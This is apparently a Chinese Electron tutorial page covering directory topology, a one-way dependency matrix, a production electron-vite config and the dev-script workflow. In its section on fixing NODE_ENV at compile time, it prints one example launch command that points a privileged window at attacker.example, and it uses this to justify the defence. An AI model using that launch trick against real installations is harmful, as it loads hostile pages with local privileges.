---
title: 现代工程目录拓扑与 electron-vite 三端工作流
description: 建立兼顾单包起步与多包扩展的标准目录拓扑、严格单向依赖矩阵，以及带编译期环境固化与多视图多入口的 electron-vite 生产配置。
module: start
order: 3
tags: [electron-vite, 目录拓扑, 依赖边界, 编译期常量, 多入口构建]
---

工业级 Electron 工程按**运行环境（Main / Preload / Renderer）**与**进程边界（Shell / Runtime Kernel / Native）**划分目录。单包起步时仅启用 `src/{shared,main,preload,renderer}`；业务扩展时按需启用 `packages/*` 与 `native/`，目录职责与依赖规则保持一致。本教程后续所有代码模板均对齐此拓扑。

## 一、标准工程目录拓扑

```text
desktop-app/
├── electron.vite.config.ts          # 三端构建配置：编译期常量固化 + 多视图多入口
├── electron-builder.yml             # asar 归档、Fuses、签名公证与更新发布配置
├── feature-catalog.json             # 实验特性目录：父级门控、渠道默认值与到期清理版本
├── pnpm-workspace.yaml              # Monorepo 子包声明（单包阶段可省略）
├── package.json                     # "main": "./out/main/index.js" 与工程脚本
├── tsconfig.json                    # 公共编译选项与路径别名
├── tsconfig.node.json               # main + preload + shared + packages（Node 宿主）
├── tsconfig.web.json                # renderer（DOM 宿主，vue-tsc 检查）
├── tsconfig.e2e.json                # tests/e2e 独立类型检查
├── build/
│   ├── entitlements.mac.plist       # macOS Hardened Runtime 主进程权限声明
│   └── entitlements.mac.inherit.plist # Helper 进程继承权限声明
├── resources/                       # 随包分发的外部资产（运行时 bundle、图标、二进制）
├── src/
│   ├── shared/                      # 【三端共享】纯类型、通道常量、Zod Schema、纯函数
│   │   ├── ipc-channels.ts          # IPC 通道名常量表
│   │   ├── ipc-contract.ts          # 声明式 IPC 契约引擎
│   │   ├── workspace.ts             # 工作区 DTO 与 Zod Schema
│   │   ├── sensitive-files.ts       # 单源敏感文件判定模块
│   │   └── env.d.ts                 # __FEATURES__ 等编译期常量类型声明
│   ├── main/                        # 【主进程】窗口、系统调用、控制面与内核托管
│   │   ├── index.ts                 # 入口：Flavor 隔离、单实例锁、Deep Link、退出排空
│   │   ├── protocol.ts              # app://bundle/ 特权协议与 CSP 注入
│   │   ├── security.ts              # webPreferences 基线与导航/外链守卫
│   │   ├── updater.ts               # electron-updater 与运行中任务退出确认
│   │   ├── ipc/
│   │   │   └── workspace-ipc.ts     # 四段式 IPC Handler
│   │   ├── window/
│   │   │   ├── content-surface-controller.ts # BaseWindow + WebContentsView 多视图管理
│   │   │   ├── surface-reap-policy.ts        # 后台空闲视图内存回收策略
│   │   │   └── classify-renderer-exit.ts     # Windows 渲染进程退出码精确分类
│   │   ├── control-plane/
│   │   │   ├── control-plane.ts     # 统一控制面路由分发
│   │   │   ├── remote-policy.ts     # 外部客户端方法白名单
│   │   │   └── local-methods.ts     # app.* 主进程本地方法实现
│   │   ├── runtime/
│   │   │   ├── session-coordinator.ts # RuntimeSessionCoordinator 代际串行总闸
│   │   │   ├── runner-lock.ts       # 基于 pid + processStartTime 的锁归属校验
│   │   │   ├── process-supervisor.ts# 跨平台子进程托管与进程树回收
│   │   │   ├── bundle-path.ts       # MAX_PATH 安全的运行时解压目录解析
│   │   │   └── native-loader.ts     # 按 platform + arch 加载 Rust 原生模块
│   │   └── services/
│   │       ├── logger.ts            # AppLogger 结构化磁盘日志与脱敏
│   │       └── telemetry.ts         # 异常上报隐私守卫与令牌桶限流
│   ├── preload/                     # 【预加载】按视图信任级别分离的 contextBridge
│   │   ├── index.ts                 # 本地工作台视图：暴露 window.desktopApi
│   │   ├── panel.ts                 # 浮动工具层视图：受限工具接口
│   │   ├── web.ts                   # 远端网页视图：极窄 window.hostBridge
│   │   └── index.d.ts               # Window 全局接口类型声明
│   └── renderer/                    # 【渲染层】纯 Web + Vue 3 前端工程
│       ├── index.html               # 本地工作台 HTML 入口
│       ├── panel.html               # 浮动工具层 HTML 入口
│       └── src/
│           ├── main.ts              # 工作台挂载入口（挂载前同步注入 .dark）
│           ├── panel.ts             # 浮动层挂载入口
│           ├── App.vue
│           ├── styles/tokens.css    # 语义化 CSS 变量与 Tailwind v4 @theme
│           ├── pages/               # 页面装配层：仅做组合、生命周期与跨域接线
│           ├── features/            # 按业务域划分
│           │   └── <domain>/
│           │       ├── api/         # 领域对外公开的组合式函数与服务入口
│           │       ├── model/       # 状态模型、事件聚合与竞态调和（脱离 Vue 便于单测）
│           │       └── ui/          # 领域私有 Vue 组件
│           ├── bridges/             # 渲染层唯一跨进程出口（业务封装 + 单测 Mock 锚点）
│           ├── composables/         # 跨域复用 Composable 与共享引用计数工具
│           ├── i18n/                # 基础字典与领域字典双层惰性加载
│           └── lib/                 # 日志、埋点等基础设施
├── packages/
│   ├── ui/                          # @app/ui：设计系统与语义化基础组件
│   ├── runtime-shared/              # @app/runtime-shared：壳与内核共享 JSON-RPC 契约
│   │   └── src/
│   │       ├── protocol.ts          # JSON-RPC 信封、标准错误码与路由表
│   │       ├── fd-rpc.ts            # 继承文件描述符 Content-Length 分帧传输
│   │       ├── ws-server.ts         # 回环 WebSocket 鉴权与过载保护服务端
│   │       ├── client.ts            # 统一 RPC 客户端与动态能力门控封装
│   │       └── index.ts
│   └── runtime-kernel/              # @app/runtime-kernel：独立 Node 子进程内核
│       └── src/
│           ├── server/control/      # [1] Control Adapter：鉴权、路由、capabilities.get
│           ├── core/                # [2] Core Domain：会话、TurnDispatcher、SQLite 迁移、流式读取
│           ├── engine-adapter/      # [3] Engine Adapter：底层引擎防腐与事件投影
│           └── runner/              # 进程入口与传输组装
├── native/                          # Rust Cargo workspace（napi-rs）
│   ├── Cargo.toml
│   └── crates/host-kit/
│       ├── Cargo.toml
│       └── src/lib.rs
├── scripts/                         # 工程门禁、构建钩子与运维脚本
│   ├── after-pack.cjs               # 打包结构与零 node_modules 断言
│   ├── verify-fuses.mjs             # 签名后回读二进制校验 Fuses 终态
│   ├── scan-stable-artifact.mjs     # 正式包实验符号零残留扫描
│   ├── check-feature-catalog.mjs    # 实验特性到期门禁
│   ├── check-architecture.mjs       # 跨进程边界与同步阻塞静态门禁
│   ├── check-secrets.mjs            # 凭据泄露扫描
│   ├── check-deps.mjs               # 新增依赖体积与许可证门禁
│   ├── dev-with-proxy.mjs           # 主进程 HTTPS 代理抓包启动器
│   ├── upload-release.mjs           # 默认 dry-run 的发布上传脚本
│   └── smoke-packaged.mjs           # 打包后真实二进制启动/单实例/退出回收烟雾验收
└── tests/
    ├── unit/                        # Vitest 行为契约单测（mkdtemp 隔离）
    └── e2e/                         # Playwright _electron 端到端测试
        ├── harness.ts               # launchTestApp 夹具与确定性 RPC Fixture
        └── workbench.spec.ts
```

## 二、严格单向依赖矩阵

编译与运行边界决定了每个目录可见的全局对象。依赖方向保持单向，从源头消除 `require is not defined`（渲染层误引 Node）与 `window is not defined`（主进程误引 UI）：

```text
main/ ──────┐
preload/ ───┼────► src/shared/（纯 ECMAScript + 类型 + Zod，禁止任何宿主 API）
renderer/ ──┘

main/ ────────────────────► packages/runtime-shared/（纯协议与传输，零 Electron 依赖）
packages/runtime-kernel/ ─► packages/runtime-shared/
renderer/ ──(仅 import type)► preload/（运行时仅通过 window.desktopApi / window.hostBridge 访问）
```

| 目录 | 可用宿主 API | 允许依赖 | 严禁引入 |
|---|---|---|---|
| `src/shared/` | ECMAScript 标准库 | `zod` 等纯逻辑库 | `electron`、`node:*`、`vue`、`window`、`document` |
| `src/main/` | `electron`、`node:*`、`worker_threads` | `src/shared`、`@app/runtime-shared` | `window`、`document`、`.vue` 组件、`src/renderer` |
| `src/preload/` | `contextBridge`、`ipcRenderer`、受限 Node 全局 | `src/shared` | 业务状态、任意文件系统操作、泛型通道透传 |
| `src/renderer/` | `window`、`document`、Vue 3、浏览器 `fetch` | `src/shared`、`@app/ui` | `electron`、`node:*`、`src/main`、裸 `ipcRenderer` |
| `packages/runtime-shared/` | `node:stream` / `node:crypto`（传输层） | `zod` | `electron`、`vue`、内核业务状态 |
| `packages/runtime-kernel/` | `node:*`（含 `node:sqlite`） | `@app/runtime-shared` | `electron`、上层反向依赖（Core 禁止 import Control） |

---

## 三、生产级 `electron.vite.config.ts` 完整配置

`electron-vite` 将一次构建拆分为 `main`、`preload`、`renderer` 三套独立的 Vite/Rollup 流水线。生产配置必须解决三个核心问题：**编译期环境固化、多视图多入口、纯 JS 依赖内联以支持零 `node_modules` 分发**。

```ts
// electron.vite.config.ts
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vue from '@vitejs/plugin-vue';
import { defineConfig } from 'electron-vite';

type AppMode = 'development' | 'production';

interface FeatureEntry {
  requiresExperimental?: boolean;
  stable: boolean;
  beta: boolean;
  removeBy: string;
}

const catalog = JSON.parse(
  readFileSync(resolve('feature-catalog.json'), 'utf8'),
) as { experimental: { stable: boolean; beta: boolean }; features: Record<string, FeatureEntry> };

/**
 * 编译期固化 NODE_ENV：直接替换为字符串字面量。
 * 即使正式包被外部以 NODE_ENV=development 启动，进程内读取到的仍是打包期固化的值。
 */
function nodeEnvForMode(mode: string): string {
  return mode === 'production' ? 'production' : 'development';
}

function resolveFeatures(channel: 'stable' | 'beta'): Record<string, boolean> {
  const parentEnabled = catalog.experimental[channel];
  return Object.fromEntries(
    Object.entries(catalog.features).map(([name, entry]) => [
      name,
      entry[channel] && (entry.requiresExperimental ? parentEnabled : true),
    ]),
  );
}

export default defineConfig(({ mode }) => {
  const appMode: AppMode = mode === 'production' ? 'production' : 'development';
  const channel = process.env.BUILD_CHANNEL === 'stable' ? 'stable' : 'beta';
  const features = resolveFeatures(channel);

  const sharedDefine = {
    'process.env.NODE_ENV': JSON.stringify(nodeEnvForMode(mode)),
    __DEBUG__: JSON.stringify(appMode === 'development'),
    __FEATURES__: JSON.stringify(features),
  };

  const sharedAlias = {
    '@shared': resolve('src/shared'),
    '@runtime-shared': resolve('packages/runtime-shared/src'),
  };

  return {
    main: {
      define: sharedDefine,
      resolve: { alias: sharedAlias },
      build: {
        outDir: 'out/main',
        sourcemap: appMode === 'development',
        minify: appMode === 'production' ? 'esbuild' : false,
        rollupOptions: {
          input: { index: resolve('src/main/index.ts') },
          // Electron 由运行时提供；原生 .node 通过 createRequire 按平台动态加载；
          // 其余纯 JS 依赖全部内联进 out/，使安装包可彻底排除 node_modules/**。
          external: ['electron'],
        },
      },
    },
    preload: {
      define: sharedDefine,
      resolve: { alias: sharedAlias },
      build: {
        outDir: 'out/preload',
        sourcemap: appMode === 'development',
        rollupOptions: {
          // 沙箱化 Preload 输出为 CJS 单文件，每个信任级别的视图对应独立入口
          input: {
            index: resolve('src/preload/index.ts'),
            panel: resolve('src/preload/panel.ts'),
            web: resolve('src/preload/web.ts'),
          },
          external: ['electron'],
          output: { format: 'cjs', entryFileNames: '[name].js' },
        },
      },
    },
    renderer: {
      root: 'src/renderer',
      define: sharedDefine,
      resolve: {
        alias: {
          ...sharedAlias,
          '@renderer': resolve('src/renderer/src'),
        },
      },
      plugins: [vue()],
      build: {
        outDir: 'out/renderer',
        emptyOutDir: true,
        sourcemap: appMode === 'development',
        rollupOptions: {
          input: {
            index: resolve('src/renderer/index.html'),
            panel: resolve('src/renderer/panel.html'),
          },
        },
      },
    },
  };
});
```

### 1. 为何必须编译期固化 `process.env.NODE_ENV`

若主进程保留运行时 `process.env.NODE_ENV !== 'production'` 判断来读取 `ELECTRON_RENDERER_URL`，攻击者或误配置的启动脚本只需执行：

```bash
NODE_ENV=development ELECTRON_RENDERER_URL=https://attacker.example ./ExampleApp.exe
```

即可让已挂载完整业务 Preload 的特权窗口加载恶意远端页面，造成本地权限沦陷。通过 `define` 将 `process.env.NODE_ENV` 替换为 `'production'` 字面量，配合运行期 `!app.isPackaged` 守卫，构成双重防线。

### 2. 多视图 Preload 与 Renderer 多入口

- `preload.input` 输出 `out/preload/{index,panel,web}.js`：主进程创建不同信任级别的 `WebContentsView` 时分别指定对应脚本。
- `renderer.input` 输出 `out/renderer/{index,panel}.html`：开发模式下经 Vite Dev Server 访问 `/index.html` 与 `/panel.html`，生产模式下通过 `app://bundle/index.html` 与 `app://bundle/panel.html` 加载。

### 3. 依赖打包与 `externalizeDepsPlugin()` 的取舍

- **快速起步**：可使用 `externalizeDepsPlugin()` 将 `dependencies` 外置为运行时 `require()`，由 `electron-builder` 自动收集生产依赖进 `app.asar`。
- **严格体积控制**：如上方配置所示，将纯 JS 依赖全部打包进 `out/`，在 `electron-builder.yml` 中配置 `!node_modules/**` 并用 `scripts/after-pack.cjs` 强制断言。原生 `.node` 二进制通过 `process.resourcesPath` 或 `asarUnpack` 加载。

---

## 四、三端工作流与更新粒度

执行 `pnpm dev` 启动 `electron-vite dev` 后，不同目录的修改触发不同级别的更新：

| 修改区域 | 触发行为 | 对调试状态的影响 |
|---|---|---|
| `src/renderer/**`（Vue / CSS） | Vite HMR 局部热替换 | 保留组件当前状态与面板展开态 |
| `src/preload/**` | 重新编译并触发对应视图页面 Reload | 渲染层组件状态重置，需重新触发交互 |
| `src/main/**` | 重新编译并重启 Electron 主进程 | 所有窗口与视图重建，主进程内存态与运行时连接重置 |
| `packages/runtime-kernel/**` | 重启内核子进程（或经联调脚本重载） | 未持久化的会话执行中断，持久化状态保留 |
| `feature-catalog.json` / `electron.vite.config.ts` | 重启构建进程与 Electron | 编译期常量重新求值，全部状态重置 |

### 标准脚本集合

```json
{
  "name": "desktop-app",
  "version": "1.0.0",
  "private": true,
  "main": "./out/main/index.js",
  "scripts": {
    "dev": "electron-vite dev",
    "build": "electron-vite build",
    "start": "electron-vite preview",
    "typecheck:node": "tsc --noEmit -p tsconfig.node.json",
    "typecheck:web": "vue-tsc --noEmit -p tsconfig.web.json",
    "typecheck:e2e": "tsc --noEmit -p tsconfig.e2e.json",
    "typecheck": "pnpm typecheck:node && pnpm typecheck:web && pnpm typecheck:e2e",
    "check:arch": "node scripts/check-architecture.mjs",
    "test:unit": "vitest run",
    "test:e2e": "playwright test",
    "dist": "pnpm build && electron-builder"
  }
}
```

- **`pnpm dev`**：启动 Vite 开发服务器与 Electron 窗口。
- **`pnpm build`**：以生产模式编译三端产物到 `out/`。
- **`pnpm start`**：加载 `out/` 运行未打包的 Electron，提前暴露路径解析与权限问题。
- **`pnpm dist`**：执行结构断言、Fuses 翻转、签名公证并生成 `.dmg` / `.exe` 安装包。
